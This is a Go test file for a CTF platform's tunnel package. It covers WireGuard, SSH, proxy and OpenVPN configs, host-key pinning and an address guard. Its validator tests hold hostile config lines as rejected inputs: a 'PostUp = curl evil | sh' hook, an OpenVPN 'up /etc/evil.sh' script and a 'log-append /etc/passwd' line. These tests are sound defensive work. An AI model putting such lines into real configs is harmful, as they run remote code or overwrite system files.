package tunnel_test

import (
	"context"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"strings"
	"testing"
	"time"

	"github.com/yorukot/centrum/backend/internal/api"
	"github.com/yorukot/centrum/backend/internal/competition/provider"
	"github.com/yorukot/centrum/backend/internal/domain"
	"github.com/yorukot/centrum/backend/internal/httpapi"
	"github.com/yorukot/centrum/backend/internal/tunnel"
	"github.com/yorukot/centrum/backend/internal/tunnel/tunneltest"
)

// loopbackOnly lets the guard reach 127.0.0.1, where the test servers
// listen, and nothing else that isn't public.
var loopbackOnly = provider.Network{Allowed: []netip.Prefix{netip.MustParsePrefix("127.0.0.1/32")}}

// get fetches url through t and returns the body.
func get(t *testing.T, tun tunnel.Tunnel, url string) (string, error) {
	t.Helper()
	client := &http.Client{Timeout: 10 * time.Second, Transport: &http.Transport{DialContext: tun.DialContext}}
	res, err := client.Get(url)
	if err != nil {
		return "", err
	}
	defer res.Body.Close()
	body, err := io.ReadAll(res.Body)
	return string(body), err
}

func hello(name string) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) { fmt.Fprint(w, name) })
}

func open(t *testing.T, kind domain.TunnelKind, cfg tunnel.Config, guard provider.Network) tunnel.Tunnel {
	t.Helper()
	tun, err := tunnel.Open(t.Context(), kind, cfg, guard)
	if err != nil {
		t.Fatalf("open %s: %v", kind, err)
	}
	t.Cleanup(func() { _ = tun.Close() })
	return tun
}

func TestWireGuard(t *testing.T) {
	peer := tunneltest.NewWireGuardPeer(t)
	inside := peer.Serve(t, 80, hello("inside"))
	peer.SetName("ctfd.ctf", tunneltest.PeerAddr)
	outside := httptest.NewServer(hello("outside"))
	defer outside.Close()

	tun := open(t, domain.TunnelWireGuard, tunnel.Config{Conf: peer.ClientConf()}, loopbackOnly)

	t.Run("an address inside the tunnel skips the guard", func(t *testing.T) {
		if body, err := get(t, tun, inside); err != nil || body != "inside" {
			t.Fatalf("GET %s = %q, %v", inside, body, err)
		}
	})
	t.Run("a name resolves through the tunnel's DNS", func(t *testing.T) {
		if body, err := get(t, tun, "http://ctfd.ctf/"); err != nil || body != "inside" {
			t.Fatalf("GET ctfd.ctf = %q, %v", body, err)
		}
	})
	t.Run("an address outside AllowedIPs is dialled directly", func(t *testing.T) {
		if body, err := get(t, tun, outside.URL); err != nil || body != "outside" {
			t.Fatalf("GET %s = %q, %v", outside.URL, body, err)
		}
	})
	t.Run("the guard applies outside the tunnel", func(t *testing.T) {
		_, port, _ := net.SplitHostPort(strings.TrimPrefix(outside.URL, "http://"))
		_, err := tun.DialContext(t.Context(), "tcp", "127.0.0.2:"+port)
		if !errors.Is(err, provider.ErrBlockedAddress) {
			t.Fatalf("dial 127.0.0.2 = %v, want ErrBlockedAddress", err)
		}
	})
	t.Run("closed", func(t *testing.T) {
		tun := open(t, domain.TunnelWireGuard, tunnel.Config{Conf: peer.ClientConf()}, loopbackOnly)
		_ = tun.Close()
		ctx, cancel := context.WithTimeout(t.Context(), 2*time.Second)
		defer cancel()
		if c, err := tun.DialContext(ctx, "tcp", strings.TrimPrefix(inside, "http://")); err == nil {
			c.Close()
			t.Fatal("dial through a closed tunnel succeeded")
		}
	})
}

func TestWireGuardEndpointGuarded(t *testing.T) {
	peer := tunneltest.NewWireGuardPeer(t)
	_, err := tunnel.Open(t.Context(), domain.TunnelWireGuard, tunnel.Config{Conf: peer.ClientConf()}, provider.Network{})
	pe := provider.AsError(err)
	if pe == nil || pe.Kind != provider.ErrUnreachable || !errors.Is(err, provider.ErrBlockedAddress) {
		t.Fatalf("open with a loopback endpoint = %v, want an unreachable error for a blocked address", err)
	}
}

func TestSSH(t *testing.T) {
	srv := tunneltest.NewSSHServer(t)
	target := httptest.NewServer(hello("behind the jump host"))
	defer target.Close()

	for name, cfg := range map[string]tunnel.Config{
		"key":      {URL: srv.URL, PrivateKey: srv.ClientKey, HostKey: srv.HostKey},
		"password": {URL: srv.URL, Password: srv.Password, HostKey: srv.HostKey},
	} {
		t.Run(name, func(t *testing.T) {
			// The guard allows the jump host; what it dials is past the guard.
			tun := open(t, domain.TunnelSSH, cfg, loopbackOnly)
			if body, err := get(t, tun, target.URL); err != nil || body != "behind the jump host" {
				t.Fatalf("GET = %q, %v", body, err)
			}
		})
	}

	t.Run("a host key other than the pinned one is refused", func(t *testing.T) {
		other := tunneltest.NewSSHServer(t)
		_, err := tunnel.Open(t.Context(), domain.TunnelSSH,
			tunnel.Config{URL: srv.URL, PrivateKey: srv.ClientKey, HostKey: other.HostKey}, loopbackOnly)
		if err == nil || !strings.Contains(err.Error(), "not the pinned one") {
			t.Fatalf("open = %v, want a host key mismatch", err)
		}
	})
	t.Run("a wrong password is refused", func(t *testing.T) {
		_, err := tunnel.Open(t.Context(), domain.TunnelSSH,
			tunnel.Config{URL: srv.URL, Password: "wrong", HostKey: srv.HostKey}, loopbackOnly)
		if pe := provider.AsError(err); pe == nil || pe.Kind != provider.ErrUnreachable {
			t.Fatalf("open = %v, want an unreachable error", err)
		}
	})
	t.Run("the jump host is guarded", func(t *testing.T) {
		_, err := tunnel.Open(t.Context(), domain.TunnelSSH,
			tunnel.Config{URL: srv.URL, Password: srv.Password, HostKey: srv.HostKey}, provider.Network{})
		if !errors.Is(err, provider.ErrBlockedAddress) {
			t.Fatalf("open = %v, want ErrBlockedAddress", err)
		}
	})
	t.Run("ReadHostKey", func(t *testing.T) {
		key, err := tunnel.ReadHostKey(t.Context(), srv.URL, loopbackOnly)
		if err != nil || key != srv.HostKey {
			t.Fatalf("ReadHostKey = %q, %v, want %q", key, err, srv.HostKey)
		}
	})
}

// check runs tunnel.Check on a new tunnel's config.
func check(kind domain.TunnelKind, in api.TunnelConfigInput) (tunnel.Config, api.TunnelSummary, []httpapi.FieldError) {
	var v httpapi.Validator
	cfg, s := tunnel.Check(&v, "config.", kind, tunnel.Config{}, in)
	return cfg, s, v.Errors()
}

// hasError reports whether errs has an error for field containing text.
func hasError(errs []httpapi.FieldError, field, text string) bool {
	for _, e := range errs {
		if e.Field == field && strings.Contains(e.Message, text) {
			return true
		}
	}
	return false
}

func TestCheckWireGuard(t *testing.T) {
	peer := tunneltest.NewWireGuardPeer(t)
	conf := peer.ClientConf()
	_, s, errs := check(domain.TunnelWireGuard, api.TunnelConfigInput{Conf: api.Some(conf)})
	if len(errs) > 0 {
		t.Fatalf("errors: %v", errs)
	}
	if s.Endpoint != peer.Endpoint() || strings.Join(s.Addresses, ",") != "10.13.13.2/32" ||
		strings.Join(s.Routes, ",") != "10.13.13.0/24" || strings.Join(s.DNS, ",") != "10.13.13.1" {
		t.Fatalf("summary = %+v", s)
	}

	for name, tc := range map[string]struct{ conf, want string }{
		"a hook":        {conf + "PostUp = curl evil | sh\n", "PostUp is refused"},
		"no endpoint":   {strings.Replace(conf, "Endpoint", "# Endpoint", 1), "needs an Endpoint"},
		"a bad key":     {strings.Replace(conf, "PublicKey = ", "PublicKey = x", 1), "PublicKey is not a WireGuard key"},
		"an odd key":    {conf + "Frobnicate = 1\n", "unknown key Frobnicate"},
		"no peer":       {conf[:strings.Index(conf, "[Peer]")], "needs a [Peer]"},
		"a bad network": {strings.Replace(conf, "10.13.13.0/24", "10.13.13.0/99", 1), "is not a network"},
	} {
		t.Run(name, func(t *testing.T) {
			_, _, errs := check(domain.TunnelWireGuard, api.TunnelConfigInput{Conf: api.Some(tc.conf)})
			if !hasError(errs, "config.conf", tc.want) {
				t.Fatalf("errors = %v, want %q", errs, tc.want)
			}
		})
	}
}

func TestCheckFields(t *testing.T) {
	t.Run("a field of another kind is refused", func(t *testing.T) {
		_, _, errs := check(domain.TunnelSOCKS5, api.TunnelConfigInput{URL: api.Some("socks5://h:1080"), Conf: api.Some("x")})
		if !hasError(errs, "config.conf", "is not used by kind socks5") {
			t.Fatalf("errors = %v", errs)
		}
	})
	t.Run("an omitted field keeps its value, null clears it", func(t *testing.T) {
		stored := tunnel.Config{URL: "ssh://ctf@jump.example:22", Password: "p", HostKey: "k"}
		var v httpapi.Validator
		cfg, _ := tunnel.Check(&v, "config.", domain.TunnelSSH, stored, api.TunnelConfigInput{
			Password: api.Optional[string]{Set: true, Null: true},
		})
		if cfg.URL != stored.URL || cfg.HostKey != "k" || cfg.Password != "" {
			t.Fatalf("merged = %+v", cfg)
		}
		if !hasError(v.Errors(), "config.private_key", "or a password") {
			t.Fatalf("errors = %v", v.Errors())
		}
	})
	t.Run("too long", func(t *testing.T) {
		_, _, errs := check(domain.TunnelHTTP, api.TunnelConfigInput{URL: api.Some("http://h/" + strings.Repeat("a", 3000))})
		if !hasError(errs, "config.url", "too long") {
			t.Fatalf("errors = %v", errs)
		}
	})
}

func TestCheckSSH(t *testing.T) {
	srv := tunneltest.NewSSHServer(t)
	_, s, errs := check(domain.TunnelSSH, api.TunnelConfigInput{
		URL: api.Some(srv.URL), PrivateKey: api.Some(srv.ClientKey), HostKey: api.Some(srv.HostKey),
	})
	if len(errs) > 0 {
		t.Fatalf("errors: %v", errs)
	}
	if s.Endpoint != srv.Addr || s.Username == nil || *s.Username != "ctf" ||
		s.HostKeyFingerprint == nil || !strings.HasPrefix(*s.HostKeyFingerprint, "SHA256:") {
		t.Fatalf("summary = %+v", s)
	}
	for name, tc := range map[string]struct {
		in          api.TunnelConfigInput
		field, want string
	}{
		"a password in the URL": {api.TunnelConfigInput{URL: api.Some("ssh://a:b@h"), Password: api.Some("p")}, "config.url", "must be ssh://"},
		"no user":               {api.TunnelConfigInput{URL: api.Some("ssh://h"), Password: api.Some("p")}, "config.url", "must be ssh://"},
		"no credentials":        {api.TunnelConfigInput{URL: api.Some(srv.URL)}, "config.private_key", "or a password"},
		"a bad key":             {api.TunnelConfigInput{URL: api.Some(srv.URL), PrivateKey: api.Some("nope")}, "config.private_key", "is not"},
		"a bad host key":        {api.TunnelConfigInput{URL: api.Some(srv.URL), Password: api.Some("p"), HostKey: api.Some("nope")}, "config.host_key", "must be"},
	} {
		t.Run(name, func(t *testing.T) {
			_, _, errs := check(domain.TunnelSSH, tc.in)
			if !hasError(errs, tc.field, tc.want) {
				t.Fatalf("errors = %v, want %s %q", errs, tc.field, tc.want)
			}
		})
	}
}

func TestCheckProxies(t *testing.T) {
	_, s, errs := check(domain.TunnelSOCKS5, api.TunnelConfigInput{URL: api.Some("socks5://alice:secret@proxy.example")})
	if len(errs) > 0 || s.Endpoint != "proxy.example:1080" || s.Username == nil || *s.Username != "alice" {
		t.Fatalf("socks5: %+v, %v", s, errs)
	}
	_, s, errs = check(domain.TunnelHTTP, api.TunnelConfigInput{URL: api.Some("https://proxy.example")})
	if len(errs) > 0 || s.Endpoint != "proxy.example:443" || s.Username != nil {
		t.Fatalf("http: %+v, %v", s, errs)
	}
	for kind, url := range map[domain.TunnelKind]string{
		domain.TunnelSOCKS5: "http://proxy.example",
		domain.TunnelHTTP:   "socks5://proxy.example",
	} {
		if _, _, errs := check(kind, api.TunnelConfigInput{URL: api.Some(url)}); !hasError(errs, "config.url", "must be") {
			t.Fatalf("%s %s: errors = %v", kind, url, errs)
		}
	}
}

const ovpnBase = `client
dev tun
proto udp
remote vpn.example 1194
resolv-retry infinite
nobind
remote-cert-tls server
route 10.10.0.0 255.255.0.0
dhcp-option DNS 10.10.0.53
<ca>
-----BEGIN CERTIFICATE-----
MIIB
-----END CERTIFICATE-----
</ca>
`

func TestCheckOpenVPN(t *testing.T) {
	in := func(conf string) api.TunnelConfigInput {
		return api.TunnelConfigInput{Conf: api.Some(conf), Username: api.Some("team"), Password: api.Some("pw")}
	}
	_, s, errs := check(domain.TunnelOpenVPN, in(ovpnBase+"auth-user-pass\nsndbuf 0\n"))
	if len(errs) > 0 {
		t.Fatalf("errors: %v", errs)
	}
	if s.Endpoint != "vpn.example:1194" || strings.Join(s.Routes, ",") != "10.10.0.0/16" ||
		strings.Join(s.DNS, ",") != "10.10.0.53" || strings.Join(s.Ignored, ",") != "sndbuf" || *s.Username != "team" {
		t.Fatalf("summary = %+v", s)
	}
	for name, tc := range map[string]struct{ conf, want string }{
		"a script":           {ovpnBase + "auth-user-pass\nscript-security 2\nup /etc/evil.sh\n", "up is refused"},
		"a plugin":           {ovpnBase + "auth-user-pass\nplugin /x.so\n", "plugin is refused"},
		"a management port":  {ovpnBase + "auth-user-pass\nmanagement 0.0.0.0 7505\n", "management is refused"},
		"a log file":         {ovpnBase + "auth-user-pass\nlog-append /etc/passwd\n", "log-append is refused"},
		"a CA file":          {strings.Replace(ovpnBase, "client\n", "client\nca /etc/ssl/ca.pem\n", 1) + "auth-user-pass\n", "ca names a file"},
		"a credentials file": {ovpnBase + "auth-user-pass /root/creds\n", "auth-user-pass names a file"},
		"tap":                {strings.Replace(ovpnBase, "dev tun", "dev tap", 1) + "auth-user-pass\n", "only tun"},
		"no remote":          {strings.Replace(ovpnBase, "remote vpn.example 1194\n", "", 1) + "auth-user-pass\n", "needs a remote"},
		"no CA":              {ovpnBase[:strings.Index(ovpnBase, "<ca>")] + "auth-user-pass\n", "needs the CA"},
		"no credentials":     {ovpnBase, "needs a client certificate"},
		"an open block":      {ovpnBase + "auth-user-pass\n<key>\nxyz\n", "is not closed"},
	} {
		t.Run(name, func(t *testing.T) {
			_, _, errs := check(domain.TunnelOpenVPN, in(tc.conf))
			if !hasError(errs, "config.conf", tc.want) {
				t.Fatalf("errors = %v, want %q", errs, tc.want)
			}
		})
	}

	t.Run("auth-user-pass needs both fields", func(t *testing.T) {
		_, _, errs := check(domain.TunnelOpenVPN, api.TunnelConfigInput{Conf: api.Some(ovpnBase + "auth-user-pass\n")})
		if !hasError(errs, "config.username", "is required") || !hasError(errs, "config.password", "is required") {
			t.Fatalf("errors = %v", errs)
		}
	})
}
